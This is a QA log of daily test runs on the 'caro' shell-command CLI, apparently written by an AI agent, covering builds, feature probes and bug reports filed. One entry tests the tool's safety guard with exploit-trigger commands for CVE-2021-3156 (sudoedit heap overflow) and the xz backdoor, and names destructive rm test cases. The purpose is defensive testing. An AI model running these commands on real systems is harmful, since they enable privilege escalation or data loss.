- Next Slot C candidate: surface #17 `caro completion bash/zsh/fish` (last tested 2026-11-11; known FAIL on unknown shell under #1750).

---

## 2026-12-09 — Scheduled run (Slot A + Slot B none + Slot C #3)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: checkout at `/home/user/caro` on `claude/laughing-cannon-vwrnu1`; `cargo`, `gh`, `rustc`, `python3` present; `bin/routine-status` works. `gh auth status` reports the `GH_TOKEN` invalid, but `gh api repos/wildcard/caro` succeeds (known quirk). SessionStart hook flags `shellcheck` missing; irrelevant to this routine.
**State source**: `state/qa-rotation/` restored with `bin/routine-status state get` (all four files exit 0, so prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built with `cargo build --release --no-default-features --features embedded-cpu` (PASS, 2m 41s). `origin/main` is still `aa1b0e6`.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| release build (embedded-cpu) | PASS | Finished in 2m 41s |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)`, rc 0 |
| `caro --help` | PASS | rc 0, 118 lines |
| `caro doctor` | PASS | rc 0; advisory only: no model yet, Ollama not installed, guard hook not installed |
| `caro -p 'list files' --dry-run` | PASS | rc 0; static matcher gave `ls -la`; no model download |

### Slot B — Recent diff

None. `gh api search/issues` with `is:pr is:merged merged:>2026-11-02` returned 0. `git rev-list --count aa1b0e6..origin/main` returned 0.

### Slot C — Surface #3 telemetry consent persistence (oldest testable row, 2026-10-11)

Used isolated HOME dirs in the scratchpad. Each case ran `caro -p 'list files' --dry-run`.
- Run 1 with stdin at EOF: banner shown, consent declined, `[telemetry] enabled = false, first_run = false` written. Run 2: no banner, no prompt. **PASS** (decline persists).
- Pty run, answer `y`: `enabled = true` written. Run 2 (non-TTY): no banner, no prompt. **PASS** (accept persists).
- Pty run, Ctrl-C at prompt: process exits by SIGINT, no config written, prompt shows again on the next run. **PASS** (abort does not persist).
- Design note, not filed: an EOF answer on a non-interactive first run disables telemetry for good. That matches the existing decline path and the prior runs' notes, so it is treated as expected.

### Findings

None. No issue filed. No bug reproduced with prior passing evidence, so no regression issue.

### Gaps

- Surface #20 (Ollama) not run: `ollama` is not installed.
- Surface #19 (embedded model quality) not run this pass; already FAIL under #1269.
- FLAKE-001 not triggered: `--dry-run` was served by the static matcher.

### Followups

- Next Slot C candidate: surface #11 (`caro ai --continue-session`, last tested 2026-10-19). Its known blocker is #1269 (CPU stub).

---

## 2026-12-08 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: repo checkout, `cargo`/`gh`/`git` binaries, and `bin/routine-status` all present and working. `gh auth status` reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as every prior run). SessionStart hook flags `shellcheck` missing — irrelevant to this routine (no shell-script linting in scope).
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS). `origin/main` is still `aa1b0e6` — over a month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | clean build, binary at `target/release/caro` |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, subcommands listed cleanly |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api repos/wildcard/caro/pulls?state=closed&base=main&sort=updated&direction=desc&per_page=30` shows the newest merge is still #1740 (2026-11-02, `merged_at` 07:04:15Z), matching the tested revision `aa1b0e6`.

### Slot C — Surface #30 `caro --verbose` timing output (next candidate per the 2026-12-07 note, clearing the #6/#30 tie at 2026-10-10)

- `caro -p 'list files' --dry-run --verbose` → **PASS**: debug footer shows `Backend: static-matcher, Model: qwen2.5-coder-1.5b-instruct-q4_k_m, Confidence: 1.00, Safety: Moderate` and `Generated in 32ms using static-matcher backend`.
- `caro -p 'list files' --dry-run --verbose --output json` → **PASS**: JSON adds `debug_info`, `generation_details`, and a structured `timing_info: {generation_time_ms, execution_time_ms, total_time_ms}` block; all fields populated and consistent with the text-mode footer.
- Checked `"executed": true` alongside `"dry_run": true` in the JSON — not a bug: `src/cli/mod.rs:79-86` documents `executed` as "passed safety checks and may run", distinct from whether it actually ran (`exit_code.is_some()` is the real run signal, per the code comment referencing #1217). Confirmed this is intentional, not a new finding.
- `caro -p 'find all python files modified today' --dry-run --verbose` (a second, differently-worded static-matcher hit) → **PASS**: same debug-footer shape, confirms the field format holds across prompts, not just the one canonical smoke query.

### Findings

None. No new issue filed this run — surface #30 is a clean PASS, consistent with the 2026-10-10 baseline.

### Followups

- Coverage matrix: surface #30 now tested 2026-12-08 (PASS). With the #6/#30 tie now fully cleared, the oldest testable row is #3 (Telemetry consent persistence across invocations, last tested 2026-10-11) — recommend #3 as the next Slot C candidate, ahead of #11 (2026-10-19), #17 (2026-11-11) and #18 (2026-11-12). #20 (Ollama) stays untestable (binary absent) — confirmed again this pass (`which ollama` exit 1).
- FLAKE-001: not triggered this pass — `--dry-run` was served by the static matcher with no model download attempted.

---

## 2026-12-07 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as every prior run) — repo checkout, build toolchain and `bin/routine-status` all present and working. `which shellcheck` is absent (SessionStart hook flagged it), irrelevant to this routine (no shell-script linting in scope).
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS, 2m35s). `git log -1` on `origin/main` is still `aa1b0e6` — over a month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | 2m35s, no warnings |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, 118-line help text |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api repos/wildcard/caro/pulls -X GET -f state=closed -f sort=updated -f direction=desc -f per_page=30` shows the newest merge is still #1740 (2026-11-02, `merged_at` 07:04:15Z), matching the tested revision `aa1b0e6`. (The unscoped `search/issues` endpoint used in prior runs is now rejected by this session's GitHub access — "sessions are bound to their configured repositories" — so this run used the repo-scoped `pulls` endpoint instead; same result as every run since 2026-11-02.)

### Slot C — Surface #6 Safety validation unit tests (cargo test safety) (next candidate per the 2026-12-06 note, clearing the #6/#30 tie at 2026-10-10)

- `cargo test --release --no-default-features --features embedded-cpu safety` → **PASS**: 80 tests passed, 0 failed, across the lib (`safety::*`, `caroml::validators::safety::*`, `evaluation::evaluators::safety::*`, `telemetry::redaction::*`, `prompts::risk_judge::*` — 57 tests) and every integration-test binary whose contents match `safety` (`safety_validator_contract`, `smoke_tests`, `system_integration`, `website_claims`, `vllm_backend_contract`, and others with 0-23 matches each).
- Ignored tests (all pre-existing, documented, none new): `test_safety_level_configuration` ("Test expectations don't match implementation - all safety levels currently block rm -f *.log uniformly"), `test_safety_validation_integration`/`test_safety_validation` (GGUF model required / Metal unsupported in CI), `test_safety_confirmation_required` ("Safety validation contract not fully implemented yet"), `test_safety_validator_integration` (no reason string), `test_dangerous_command_safety_blocking` (no reason string). Matches the same ignore set logged on prior passes of this surface — no regression.
- No crate-specific CVE-rules build needed this time (unlike surface #7 on 2026-12-06) — the `safety` filter matches plenty of lib/integration coverage without the `cve-rules` feature.

### Findings

None. No new issue filed this run — surface #6 is a clean PASS, same ignore set as prior passes, no regression.

### Followups

- Coverage matrix: surface #6 now tested 2026-12-07 (PASS, 80/80, up from 38 at 2026-10-10 — likely a counting-method difference, not new tests, since the filter now also matches CaroML/evaluation/telemetry modules not counted before). Next Slot C candidate: #30 (`caro --verbose` timing output), the remaining half of the 2026-10-10 tie, last tested 2026-10-10. #20 (Ollama) stays untestable (binary absent) — confirmed again this pass (`which ollama` exit 1).
- No new flakes observed; FLAKE-001 not relevant this pass (safety test suite is fully local — no model download, no backend dispatch).
- Noted, not filed: the unscoped `gh api search/issues`/`search/code` path this session's GitHub access previously allowed now returns `403` ("sessions are bound to their configured repositories"). Not a caro defect — a GitHub-access-scoping change on this session, worked around with the repo-scoped `pulls` endpoint. Flagging in case a future run needs the same workaround.

---

## 2026-12-06 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as every prior run) — repo checkout, build toolchain and `bin/routine-status` all present and working.
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS). `git log -1` on `origin/main` is still `aa1b0e6` — over a month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | [duration omitted], no warnings |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, 118-line help text |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api search/issues -f q='repo:wildcard/caro is:pr is:merged merged:>=2026-11-02'` returns the same 5 PRs already covered in every log since 2026-11-02 (#1740, #1737, #1716, #1710, #1706; total_count 5). Newest merge is still #1740 (2026-11-02), matching the tested revision `aa1b0e6`.

### Slot C — Surface #7 Safety CVE patterns (ruleset load, shell filters) (next candidate per the 2026-12-05 note, now the oldest testable row)

- Rebuilt with `cargo build --release --no-default-features --features embedded-cpu,cve-rules` (PASS) — the Slot A build omits `cve-rules`, so this surface needed its own build to exercise the real compiled ruleset instead of the empty fallback.
- `cargo test --release --features embedded-cpu,cve-rules --test cve_enforcement` → **PASS**: 4/4 (`cve_2024_3094_blocks_xz_lzma1_preset_9`, `cve_2024_3094_allows_plain_xz_compression`, `cve_compiled_blob_is_non_empty`, `builtin_rm_rf_root_still_blocks`).
- `cargo test --release --features embedded-cpu,cve-rules --lib -- safety::cve_patterns` → **PASS**: 4/4 (ruleset-load-without-panic, risk-level parsing, shell-type parsing, cross-shell filter).
- Live probe via `caro guard test <command>` (runs a literal command straight through `SafetyValidator`, no LLM generation involved) against both real rules in `data/cve_rules/` using their own documented `test_cases`:
  - CVE-2021-3156 (`sudoedit -s` trailing-backslash heap overflow): `sudoedit -s \` → **PASS** (deny, Critical, `cve-2021-3156`); `sudoedit -s AAAA…\` → **PASS** (deny, Critical, `cve-2021-3156`); `sudoedit /etc/hosts` → **PASS** (allow, Safe); `sudo vim /etc/hosts` → **PASS** (allow, Safe).
  - CVE-2024-3094 (xz backdoor trigger): `xz --lzma1=preset=9 file.txt` → **PASS** (deny, Critical, `cve-2024-3094`); `xz -z file.txt` → **PASS** (allow, Safe).
  - All 6 outcomes matched the YAML `test_cases` exactly.
- Noted, not filed: `caro guard test <cmd> --output json` doesn't switch to JSON — the trailing flag gets absorbed into the variadic `<COMMAND>...` arg instead of being parsed as `--output`. This reproduces the already-open duplicate **#1697** (`caro guard test swallows a trailing --output json`), so no new issue. Dropping `--output json` (plain text mode) made the probe itself reliable.
- Coverage gap noted, not filed: both shipped CVE rules (`CVE-2021-3156`, `CVE-2024-3094`) are `shell_specific: null`, so no live rule exercises the `Some(shell)` branch of `get_cve_compiled_patterns_for_shell` — only the lib unit test's synthetic case does, and that test's own comment calls it "vacuously true" when (as here) no CVE rule is shell-specific. This is a testing-surface limitation, not a product defect; revisit once a shell-specific CVE rule ships.

### Findings

None. No new issue filed this run — surface #7 is a clean PASS across unit tests, e2e tests, and a live binary probe.

### Followups

- Coverage matrix: surface #7 now tested 2026-12-06 (PASS). Next Slot C candidate: the #6/#30 tie at 2026-10-10 — lowest # first, so #6 (Safety validation unit tests, `cargo test safety`). #20 (Ollama) stays untestable (binary absent) — `which ollama` still exit 1.
- No new flakes observed; FLAKE-001 not relevant this pass (CVE validation is fully local, pattern-matching only — no model download, no backend dispatch).

---

## 2026-12-05 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` again reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as prior runs) — repo checkout, build toolchain and `bin/routine-status` all present and working.
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS). `git log -1` on `origin/main` is still `aa1b0e6` — over a month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | [duration omitted], no warnings |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, 118-line help text |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api search/issues -f q='repo:wildcard/caro is:pr is:merged merged:>=2026-11-02'` returns the same 5 PRs already covered in every log since 2026-11-02 (#1740, #1737, #1716, #1710, #1706; total_count 5). Newest merge is still #1740 (2026-11-02), matching the tested revision `aa1b0e6`.

### Slot C — Surface #13 `caro suggest` command suggestions (next candidate per the 2026-12-04 note, now the oldest testable row)

- `caro suggest "list files"` (no `--limit`) → **PASS**: 5 relevant suggestions (`ls -la`, `ls -d .*`, `ls -lhS`, `ls -lt`, `find . -name "*.py" -type f`), exit 0.
- `caro suggest "find large files" --limit 3` → **PASS**: 3 suggestions, correctly capped, exit 0.
- `caro suggest "asdkjaslkdj qweoiqwe"` (nonsense query) → **PASS**: `No suggestions found for 'asdkjaslkdj qweoiqwe'`, exit 1 — correct, no match exists.
- `caro suggest ""` (empty query) → **PASS**: same "no suggestions" message, exit 1 — correct.
- `caro suggest "list files" --limit -1` → **PASS**: clap rejects the negative value (`unexpected argument '-1' found`, with the `-- -1` tip), exit 2 — correct, no silent misparse.
- `caro suggest "list files" --limit 0` → **FAIL**: prints `No suggestions found for 'list files'` and exits 1, even though the identical query returns 5 real suggestions one line above with no `--limit`. Root cause confirmed by reading both code paths: `src/completion/suggest.rs:268` truncates the match list to `limit` before returning, so `limit=0` always yields an empty `Vec`; `src/main.rs:3362-3367` then treats every empty result the same way and cannot tell "the matcher found nothing" apart from "the matcher found results but the caller capped the list at zero". The message and exit code describe the `--limit` value, not the query. Severity P3 (no data loss, no safety impact; trivial workaround), but actively misleading for any script that checks the exit code or message to decide whether a query matched. Searched open and closed issues first (`"suggest" "limit 0"`, `caro suggest limit` in title) — no match, so filed rather than commented. Filed as **#1807** (P3, cli).

### Findings

- [#1807](https://github.com/wildcard/caro/issues/1807) — `cli: caro suggest --limit 0 reports "No suggestions found" even when the query matches` (P3)

### Validator check

Read back the issue body, the validator's comment, and labels per the contract. `gh api repos/wildcard/caro/issues/1807/comments` showed the expected `## ✅ Bug Report Validated` from `github-actions[bot]`, posted shortly after creation — no `awaiting-response` label, no mismatch to record. Labels landed as `bug, enhancement, safety, backend, cli, platform/linux, P3, qa` — four beyond the `bug`/`qa`/`P3`/`cli` requested, same drift pattern noted on 2026-12-03 (some other automation applies extra labels after creation). Left as-is per the contract's "do not remove a label... merely to improve counts".

### Followups

- Coverage matrix: surface #13 now tested 2026-12-05 (FAIL, #1807; the 2026-09-27 PASS only exercised default-limit and `--limit N` queries, not the `--limit 0` edge case). Next Slot C candidate: surface #7 (Safety CVE patterns, ruleset load, shell filters), last tested 2026-10-08 — now the oldest testable row, ahead of the #6/#30 tie at 2026-10-10. #20 (Ollama) stays untestable (binary absent) — confirmed again this pass (`which ollama` exit 1).
- No new flakes observed; FLAKE-001 not relevant this pass (`suggest` is a fully local static matcher — no model download, no backend dispatch).

---

## 2026-12-04 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` again reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as prior runs) — repo checkout, build toolchain and `bin/routine-status` all present and working.
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS). `git log -1` on `main` is still `aa1b0e6` — one month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | [duration omitted] |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, all subcommands listed |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api search/issues -f q='repo:wildcard/caro is:pr is:merged merged:>=2026-11-02'` returns the same 5 PRs already covered in every log since 2026-11-02 (#1740, #1737, #1716, #1710, #1706; total_count 5). Newest merge is still #1740 (2026-11-02), matching the tested revision `aa1b0e6`.

### Slot C — Surface #8 Full library test suite (`cargo test --lib`) (next candidate per the 2026-12-03 note, now the oldest testable row)

- `cargo test --release --no-default-features --features embedded-cpu --lib` → **PASS**: 768 passed, 0 failed, 1 ignored, finished (compile included). Up from 597 passed at the 2026-09-07 baseline (surface's last test date) — no regressions, no new failures. The 1 ignored test matches the long-standing ignore first logged in the 2026-05-07 bootstrap run (513 passed, 1 ignored then too); not a new gap.

### Findings

None. No new issue filed this run.

### Followups

- Coverage matrix: surface #8 now tested 2026-12-04 (PASS, 768/768, 1 ignored). Next Slot C candidate: surface #13 (`caro suggest` command suggestions), last tested 2026-09-27 — now the oldest testable row. #20 (Ollama) stays untestable (binary absent), skipped again for the oldest-date pick.
- No new flakes observed; FLAKE-001 did not recur (static matcher handled the dry-run prompt without a model download).

---

## 2026-12-03 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` again reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (same known quirk as prior runs) — repo checkout, build toolchain and `bin/routine-status` all present and working.
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --no-default-features --features embedded-cpu` (PASS). `git log -1` on `main` is still `aa1b0e6` — one month with no merges.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --no-default-features --features embedded-cpu` | PASS | [duration omitted] |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | exit 0, 118-line help text |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (declined via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api search/issues -f q='repo:wildcard/caro is:pr is:merged merged:>=2026-11-02'` returns the same 5 PRs already covered in every log since 2026-11-02 (#1740, #1737, #1716, #1710, #1706; total_count 5). Newest merge is still #1740 (2026-11-02), matching the tested revision `aa1b0e6`.

### Slot C — Surface #9 CaroML `caro new / check / list / jobs` (next candidate per the 2026-12-02 note, after #4 and #5 cleared the 2026-05-07 tie)

- `caro new my-task` on a fresh project dir → **PASS**: writes `tasks/my-task.caro` with the documented scaffold template, exit 0.
- `caro new my-task` again (same name) → **PASS**: `Error: tasks/my-task.caro already exists; refusing to overwrite`, exit 1, as documented.
- `caro new sub/dir-task` (name with `/`) → **PASS**: creates `tasks/sub/dir-task.caro`, exit 0.
- `caro check tasks/my-task.caro` on the untouched scaffold → **PASS**: `tasks/my-task.caro: ok (2 steps, 0 pragmas, 0 params)`, exit 0.
- `caro check` on a file with no `TASK` line and a bare `DO` → **PASS**: reports `line 2: expected \`TASK <title>\` as the first non-comment line`, exit 1 — correct line number and message.
- `caro check` on a nonexistent path → **PASS**: OS-level `No such file or directory (os error 2)`, exit 1.
- `caro list` (project tasks only) and `caro list --global` (empty global library) → **PASS**: both list correctly; `list` also correctly shadows a global task with a same-named project task (verified by copying `my-task.caro` into `~/.caro/library/`; only the project copy is shown, labeled `project`), matching the documented "project shadows global by name" rule.
- `caro jobs` with no `Carofile` present → **PASS**: `(no Carofile in current directory; create one to define jobs)`, exit 0.
- `caro jobs` on a correctly-shaped `Carofile` (`TASK`/`WHY`/`USE "true" AS noop`/`JOB smoke` → `RUN noop`, matching `examples/Carofile`'s grammar) → **PASS**: `Carofile: Project orchestration` then `smoke  runs: noop`, exit 0.
- `caro check` on that same, valid `Carofile` → **FAIL**: `Carofile: line 4: unknown keyword \`USE\``, exit 1. `check_file` (`src/caroml/mod.rs:51-54`) always calls the plain task-file parser and never the Carofile parser (`carofile::parse_with_path`) that `caro jobs` (`src/main.rs:1411`) already uses correctly on the identical file — confirmed by reading both code paths, not just the CLI output. `caro new`'s own scaffold comment and `check --help` both present `check` as the general `.caro` validator, with no Carofile carve-out, so this is a real gap, not user error. Searched open/closed issues and titles for "caro check" + Carofile and for "unknown keyword" first; no match (only #1181, an unrelated static-matcher issue, shares the "unknown keyword" phrase). Filed as **#1806** (P2, cli).

### Findings

- [#1806](https://github.com/wildcard/caro/issues/1806) — `cli: caro check uses the task grammar on a Carofile, rejecting USE/JOB that caro jobs accepts` (P2)

### Followups

- Coverage matrix: surface #9 now tested 2026-12-03 (FAIL, #1806); `new`, `list` and `jobs` all PASS. The 2026-05-07 tie (#4/#5/#9) is now fully cleared.
- Next Slot C candidate: surface #8 (`cargo test --lib`, full library suite), last tested 2026-09-07 — now the oldest-dated testable row. #20 (Ollama) stays untestable (binary absent), so it is skipped again for the oldest-date pick.
- Validated the filed issue after creation this time (per the 2026-12-02 lesson): used `-F body=@<file>` (typed field, not `-f`) throughout, and confirmed via `gh api .../issues/1806` that the posted body matches the drafted file and all 14 canonical headings are present. The validator workflow posted "✅ Bug Report Validated" with no `awaiting-response` label — no mismatch to record.
- Noted, not acted on: the issue landed with extra labels (`documentation`, `safety`, `backend`, `platform/linux`) beyond the four requested (`bug`, `qa`, `P2`, `cli`) — some other automation applied them after creation. Left as-is per the contract's "do not remove a label... merely to improve counts" — flagging only for awareness in case a future run needs to explain label drift.
- No new flakes observed; FLAKE-001 did not recur (static matcher handled the dry-run prompt without a model download).

---

## 2026-12-02 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron (daily QA routine).
**Preflight**: `gh auth status` reports the `GH_TOKEN` invalid, but `gh api` calls succeed against it regardless (known quirk, not a blocker) — repo checkout, build toolchain and `bin/routine-status` all present and working.
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --features embedded-cpu` (PASS). `git log -1` on `main` is still `aa1b0e6` — no merges since 2026-11-02.

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --features embedded-cpu` | PASS | [duration omitted] |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | all subcommands listed, exit 0 |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed, proxy detected; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (answered decline via `</dev/null` EOF); no model download needed |

### Slot B — Recent diff

None: `gh api search/issues -f q='repo:wildcard/caro is:pr is:merged merged:>=2026-11-02'` returns the same 5 PRs already covered in the 2026-11-30/12-01 logs (#1740, #1737, #1716, #1710, #1706). Newest merge is still #1740 (2026-11-02), matching the tested revision aa1b0e6. One month with zero merges to `main`.

### Slot C — Surface #5 `caro init` setup wizard (--minimal, --force) (oldest testable half of the 2026-05-07 tie with #9; #20 Ollama stays untestable — binary absent)

- `caro init --minimal` on a fresh `$HOME` → **PASS**: writes a complete default `config.toml` (safety/telemetry/ai/backends sections), idempotent on a second call ("caro is already configured!").
- `caro init --force` (non-interactive harness) → **PASS** as a non-interactive guard: `Error running setup wizard: Not running in a terminal`, exit 1 — correct behavior for a real wizard with no TTY.
- `caro init` (bare, first-ever call on a fresh `$HOME`) → **FAIL**: shows the telemetry banner, then immediately "caro is already configured!" — the interactive wizard (theme → shell → safety level → log level) never runs. Verified this is not a `/dev/null`-stdin artifact by spawning a real pty (`python3 -I` + `pty`) and answering the telemetry prompt with Enter: the wizard's "Let's get started." prompts still never appear; `config.toml` is written in full before the wizard's own `needs_setup()` check runs. Root cause confirmed by reading `src/main.rs:3636-3666` (telemetry first-run `save()` runs before subcommand dispatch, for every subcommand including `init`) and `src/setup/mod.rs:150` (`needs_setup()` is just `!config_path().exists()`). Filed as **#1805** (P2, cli).
- While reading `README.md`'s "Shell Integration (Optional)" section for context on this surface, found its three copy-paste snippets (`caro init zsh`, `caro init bash`, `caro init fish | source`) all use the pre-#861 command name; the real subcommand is `caro shell-init <shell>`. All three exit 2 with `error: unexpected argument '<shell>' found`. This is a regression from the #861 rename (confirmed against CHANGELOG and the old #790 audit, which recorded `caro init <shell>` as working pre-rename) — not previously filed. Filed as **#1804** (P1, docs).

### Findings

- [#1804](https://github.com/wildcard/caro/issues/1804) — `docs: README shell-integration snippets use caro init <shell> instead of caro shell-init <shell>` (P1)
- [#1805](https://github.com/wildcard/caro/issues/1805) — `cli: caro init interactive setup wizard unreachable — telemetry first-run writes config.toml before needs_setup() check` (P2)

### Followups

- Coverage matrix: surface #5 now tested 2026-12-02 (FAIL, #1805). Next Slot C candidate: surface #9 (CaroML `new/check/list/jobs`) — the remaining half of the 2026-05-07 tie.
- Note on issue filing: the first `gh api` create call for #1804 used `-f body=@<file>` (raw-field), which does **not** read file contents — it posts the literal path string. Had to `PATCH` the issue with `-F body=@<file>` (typed field) to fix it before the validator workflow's first (correctly negative, against the bad body) pass; a second validator comment confirmed the corrected body as complete. No validator mismatch — self-inflicted and self-corrected. Future runs: always use `-F body=@<file>`, never `-f`, when creating/editing issues from a drafted body file.
- No new flakes observed; FLAKE-001 did not recur (static matcher handled the dry-run prompt without a model download).

---

## 2026-12-01 — Scheduled run (Slot A + Slot C, Slot B none)

**Trigger**: scheduled cron 14:00 UTC (`trig_01Tk7DxyXV7LeYcFjgmTG1mZ`).
**State source**: `state/qa-rotation/` on `automation/routine-status`, restored via `bin/routine-status state get` (all four files returned exit 0 — prior state, not a first run).
**Revision under test**: `caro 1.5.0 (aa1b0e6 2026-11-02)`, built fresh with `cargo build --release --features embedded-cpu` (PASS).

### Slot A — Smoke

| Check | Outcome | Detail |
|---|---|---|
| `cargo build --release --features embedded-cpu` | PASS | [duration omitted] |
| `caro --version` | PASS | `caro 1.5.0 (aa1b0e6 2026-11-02)` |
| `caro --help` | PASS | all subcommands listed, exit 0 |
| `caro doctor` | PASS | advisory: no model yet, Ollama not installed, guard hook not installed; exit 0 |
| `caro -p 'list files in current directory' --dry-run` | PASS | static matcher → `ls -la`; telemetry consent shown on fresh sandbox (expected); no model download needed; FLAKE-001 did not recur |

### Slot B — Recent diff

None: no PRs merged to `main` since the last recorded surface. `gh api search/issues` for `is:pr is:merged merged:>=2026-11-02` returns the same 5 PRs already covered (#1740, #1737, #1716, #1710, #1706); newest is still #1740 (2026-11-02), matching the tested revision aa1b0e6.

### Slot C — Surface #4 `caro shell-init bash/zsh/fish` (oldest testable; #20 Ollama is the only 'never' row but `ollama` is not installed here)

- `caro shell-init bash` / `zsh` / `fish` → **PASS**, each exit 0. Output is structurally correct for all three: the wrapper function/alias, the `?` AI-keybinding block (present for all three when `ai.enabled` is true, which is the config default), and shell-appropriate syntax (`bind -x` for bash, `zle`/`bindkey` for zsh, `commandline -r` for fish).
- `bash -n` on the emitted bash script → **PASS** (no syntax errors). `zsh`/`fish` interpreters are not installed in this sandbox, so only static inspection was possible for those two — flagged as a coverage gap, not a failure.
- `caro shell-init bash --disable-ai` → **PASS**: omits the AI-keybinding block.
- `caro shell-init powershell` (unsupported shell) → **PASS**: `Error: unsupported shell: powershell. Supported: bash, zsh, fish`, exit 1.
